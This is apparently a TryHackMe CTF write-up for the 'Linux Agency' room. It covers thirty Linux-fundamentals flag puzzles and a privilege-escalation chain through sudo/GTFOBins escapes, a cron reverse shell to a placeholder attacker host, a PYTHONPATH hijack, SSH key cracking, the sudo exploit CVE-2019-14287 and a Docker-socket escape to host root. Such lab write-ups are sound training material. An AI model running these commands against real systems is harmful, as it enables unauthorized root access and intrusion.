---
layout: post
mermaid: true
title: "Linux Agency"
date: 2026-12-26
categories: [CTF, Privesc]
tags: [linux, privilege-escalation, gtfobins, sudo, docker-escape, ssh]
---

## Overview

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **URL** | <a href="https://tryhackme.com/room/linuxagency" target="_blank">https://tryhackme.com/room/linuxagency</a> |
| **Focus** | A long Linux chain: sudo and GTFOBins steps, group-based file reads, an encrypted SSH key, and a Docker container escape |

The room has two parts, both long:

- **Task 3 (Linux fundamentals):** thirty accounts (`mission1` to `mission30`). Each one hides a value that is the password of the next account. You move up with `su`.
- **Task 4 (privilege escalation):** a chain across about a dozen named users that ends off the machine, as root on the host.

In total there are more than 40 flags. I won't show the flag values, but the tables below say how each one is found, with the command. The language is kept simple and the steps short.

---

## Task 3: Linux fundamentals

Initial access is SSH as `agent47` with the credentials the room gives you. The first flag is printed by the login banner (MOTD). From there, each account hides the next password. One trick per step:

| Account | How the flag is found |
|---|---|
| mission1 | Printed by the MOTD when you log in as `agent47` |
| mission2 | It is the name of a 0-byte file; `ls -la` |
| mission3 | Plain `cat flag.txt` |
| mission4 | A hidden carriage return in the file; spot it with `file` and `cat -A` |
| mission5 | Nested folder: `flag/flag.txt` |
| mission6 | Hidden file `.flag.txt`; `ls -a` |
| mission7 | Hidden and nested: `.flag/flag.txt` |
| mission8 | The home in `/etc/passwd` is a decoy; real file under `/home/mission7` |
| mission9 | File at `/`; find it with `find / -user mission8 2>/dev/null` |
| mission10 | A line inside `rockyou.txt`; `grep mission10 rockyou.txt` |
| mission11 | A deep folder maze; `grep -ilR mission .` |
| mission12 | Value in an env var set by `.bashrc` (base64, reversed); `echo $FLAG` |
| mission13 | File has mode `000`; the owner can `chmod +r` its own file |
| mission14 | Content in base64; `base64 -d` |
| mission15 | Content in binary (0/1); decode back to text |
| mission16 | Content in hex; `xxd -r -p` |
| mission17 | An ELF builds the flag at runtime; `chmod +x` and run it (nothing in `strings`) |
| mission18 | `flag.java`, XOR with key 13; reverse it in Python |
| mission19 | `ruby flag.rb`, XOR with key `'Z'` |
| mission20 | `flag.c`, XOR with key 10; compile and run |
| mission21 | `python flag.py` |
| mission22 | Restricted shell; the flag prints when bash starts: `python3 -c 'import pty;pty.spawn("/bin/bash")'` |
| mission23 | Login shell is a Python REPL; `import os; os.system("/bin/bash")` |
| mission24 | Local vhost `mission24.com` points to `127.0.0.1`; flag in the page title: `curl http://mission24.com` |
| mission25 | Binary `bribe` wants env `pocket=money`; `export pocket=money && ./bribe` |
| mission26 | `.bashrc` empties `$PATH`; restore it, then `cat flag.txt` |
| mission27 | Flag in the JPEG comment field; `file flag.jpg` or `exiftool` |
| mission28 | Fake long extension; `file` shows gzip, then `gunzip` to a GIF; `strings` + `grep` |
| mission29 | Login shell is `irb`; `system("/bin/bash")`; file `txt.galf` is reversed, use `rev` |
| mission30 | Bludit CMS; flag in a hidden `.htpasswd`; `grep -r` |
| viktor | An exposed `.git` folder; flag in the first commit message; `git log` |

Two accounts drop you into a restricted shell or a REPL instead of bash. The fix is always the same: turn the interpreter into a normal shell, as shown for `mission22` and `mission23` above.

After `viktor`, Task 4 begins.

---

## Task 4: the sudo chain

Most hops follow one pattern: `sudo -l` shows a single `NOPASSWD` rule that lets you run one program as the next user, and that program has a known escape on [GTFOBins](https://gtfobins.github.io/). When the program is a custom script, you read or hijack it instead.

| Hop | Vector | Command |
|---|---|---|
| viktor → dalia | A script owned by viktor is run by dalia through cron | Overwrite `/opt/scripts/47.sh` with a reverse shell (see below) |
| dalia → silvio | `sudo -l`: `zip` | `sudo -u silvio /usr/bin/zip /tmp/x /etc/hosts -T -TT '/bin/sh #'` |
| silvio → reza | `sudo -l`: `git` with `SETENV` | `sudo -u reza PAGER='/bin/sh -c "exec sh 0<&1"' git -p help` |
| reza → jordan | `sudo -l`: a custom Python script with `SETENV` | `sudo -u jordan PYTHONPATH=/tmp /opt/scripts/Gun-Shop.py` (flag is reversed, use `rev`) |
| jordan → ken | `sudo -l`: `less` | `sudo -u ken /usr/bin/less /etc/passwd` then `!/bin/sh` |
| ken → sean | `sudo -l`: `vim` | `sudo -u sean /usr/bin/vim -c ':!/bin/sh'` |
| sean → penelope | No sudo; the `adm` group can read `/var/log` | `grep -ir penelope /var/log` then `base64 -d` on the blob |
| penelope → maya | A setuid `base64` in the home | `./base64 /home/maya/flag.txt \| base64 -d`; the value is also maya's password, so `su maya` |

Three hops need a short explanation.

**viktor → dalia (cron + reverse shell).** `viktor` can write `/opt/scripts/47.sh`, and `dalia` runs it from cron. I replace it with a reverse shell. The shebang matters, because cron runs it with `/bin/sh`, which doesn't understand `>&` or `/dev/tcp`.

```bash
cat > /opt/scripts/47.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/<ATTACKER_PORT> 0>&1
EOF
```

**reza → jordan (Python library hijack).** The rule runs a Python script I can't read, and `SETENV` lets me set environment variables. The script runs `import shop`. `PYTHONPATH` is searched before the standard library, and a module's top-level code runs on import, so I put my own `shop.py` first in the path and it runs as the target user.

```bash
echo 'import os; os.system("/bin/bash")' > /tmp/shop.py
sudo -u jordan PYTHONPATH=/tmp /opt/scripts/Gun-Shop.py
```

**sean → penelope (adm group).** `sean` has no sudo and no setuid binary. The only thing that stands out is the `adm` group, which on Debian/Ubuntu can read `/var/log`. The next password is hidden in a fake kernel line in a hand-made `syslog.bak` (the `.bak` is the sign it was placed by hand; log rotation doesn't make that file). Search for the exact name, not for "password".

```bash
grep -ir penelope /var/log 2>/dev/null
# -> a fake kernel line in syslog.bak, with a base64 blob next to it
echo '<base64-blob>' | base64 -d
# -> "The password of penelope is <PASSWORD>"
```

The `penelope → maya` hop reuses an idea from Task 3: the file I read with the setuid `base64` is also maya's password, so a plain `su` moves me on.

---

## Cracking Robert's key

`maya`'s home has the setup for the end: a note about a target "at localhost", and an `old_robert_ssh/` folder with a private key. The key is encrypted.

```bash
head -5 old_robert_ssh/id_rsa
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,7903FE7BDBA051C4B0BF7C6C5C597E0B
```

A passphrase can't be read, only cracked. I turn the key into a hash with `ssh2john` and run John with rockyou.

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
# -> <PASSPHRASE>
```

The note said "localhost", and a second SSH service is listening only on loopback. The key is already on the machine, so I log in there as `robert`. `/.dockerenv` in `/` confirms this is a container.

```bash
ss -tlnp
LISTEN 0 128 127.0.0.1:2222 0.0.0.0:*
```

---

## Root inside the container

`robert`'s sudo rule is the setup for an old sudo bug.

```bash
sudo -l
User robert may run the following commands:
    (ALL, !root) NOPASSWD: /bin/bash
```

`(ALL, !root)` means "run bash as any user except root". [CVE-2019-14287](https://nvd.nist.gov/vuln/detail/CVE-2019-14287) gets around it: ask to run as user id `-1`. The rule only blocks id `0` (root), so `-1` passes the check; then sudo's call to change user with `-1` does nothing, and the process stays root.

```bash
sudo -u#-1 /bin/bash
id
uid=0(root) gid=0(root) groups=0(root)
```

That is root in the container, not on the host.

---

## Breaking out to the host

As root, I look at what can get me out. The container isn't privileged and has no host disks mounted, but one thing matters: the Docker socket is mounted inside it.

```bash
ls -la /var/run/docker.sock
srw-rw---- 1 root 127 0 /var/run/docker.sock
```

That socket is the API of the host's Docker daemon, which runs as root. Anyone who can reach it can start a container that mounts the host filesystem and work on it as root. A `docker` client is already in `/tmp`, so the escape is one command: mount the host's `/` and `chroot` into it.

```bash
/tmp/docker run -v /:/mnt --rm -it <image> chroot /mnt sh
id
uid=0(root) gid=0(root) groups=0(root)
```

One detail that is easy to misread: this does not leave the container. It starts a new container and chroots into the host's `/`, mounted at `/mnt`. I still have the container's namespaces (`hostname` shows a container id, `hostnamectl` is denied); only the filesystem is the host's. `-v /:/mnt` mounts the host root at `/mnt`, and `chroot /mnt` makes that the new `/` and hides everything above it. That is why `ls /mnt` is empty after the chroot (it is now the host's own `/mnt`) and the host's root shows up at `/`. The result is full root read/write on the host's filesystem, but not yet a shell in the host's own namespaces.

To get a real shell on the host, I use that file access to add my own key, then log in over the host's normal SSH service. The host allows root login, and Ubuntu's default `PermitRootLogin prohibit-password` accepts a key.

```bash
# on the attacker: make a throwaway key pair
ssh-keygen -t ed25519 -f ./la_root -N ''

# inside the chroot (writing to the host's /root)
mkdir -p /root/.ssh
echo '<my-public-key>' >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh && chmod 600 /root/.ssh/authorized_keys

# back on the attacker: straight into the host as root
ssh -i ./la_root root@<TARGET_IP>
```

Now the prompt shows the host's own hostname, not a container id: a real root shell on the host. From the host, the container's files are also readable under `/var/lib/docker/overlay2/<id>/diff/` without entering it.

---

## Attack Flow

```mermaid
graph TD
 subgraph T3["FUNDAMENTALS"]
  A["SSH as agent47"] --> B["30 missions<br/>each answer is the next password"]
 end

 subgraph SUDO["SUDO CHAIN"]
  C["Writable cron script<br/>reverse shell to next user"] --> D["GTFOBins steps<br/>zip, git, less, vim"]
  D --> E["Python PYTHONPATH hijack<br/>on a SETENV script"]
 end

 subgraph FILES["FILE READS"]
  F["adm group<br/>read planted password in syslog.bak"] --> G["setuid base64<br/>read next user files"]
  G --> H["password reused<br/>su to next user"]
 end

 subgraph KEY["KEY TO CONTAINER"]
  I["Encrypted id_rsa<br/>crack passphrase with john"] --> J["Internal SSH on 127.0.0.1:2222<br/>login as robert"]
 end

 subgraph ROOT["ROOT AND ESCAPE"]
  K["sudo CVE-2019-14287<br/>root in container"] --> L["Mounted docker.sock<br/>run container with host / mounted"]
  L --> M["chroot plus SSH key<br/>root on the host"]
 end

 B --> C
 E --> F
 H --> I
 J --> K
```

---

## Key Takeaways

**Check for reuse first.** Twice the answer was a value I already had, and that value was also the account's password. I wasted time calling an account a dead end when a plain `su` was the way in.

**Groups are a capability.** `adm` gives read access to `/var/log`, and the next password was planted there. If an account has no sudo and no setuid binary, check its groups.

**A setuid copy of a normal tool is a file read.** `base64` only encodes, but setuid to another user it reads any file that user can read. GTFOBins lists this for many ordinary programs.

**The Docker socket inside a container is root on the host.** A mounted `/var/run/docker.sock` lets you start a container that mounts the host's `/` and chroot into it. No kernel exploit, no privileged container.

**`(ALL, !root)` is not a boundary.** On vulnerable sudo versions, `sudo -u#-1` runs as root anyway.
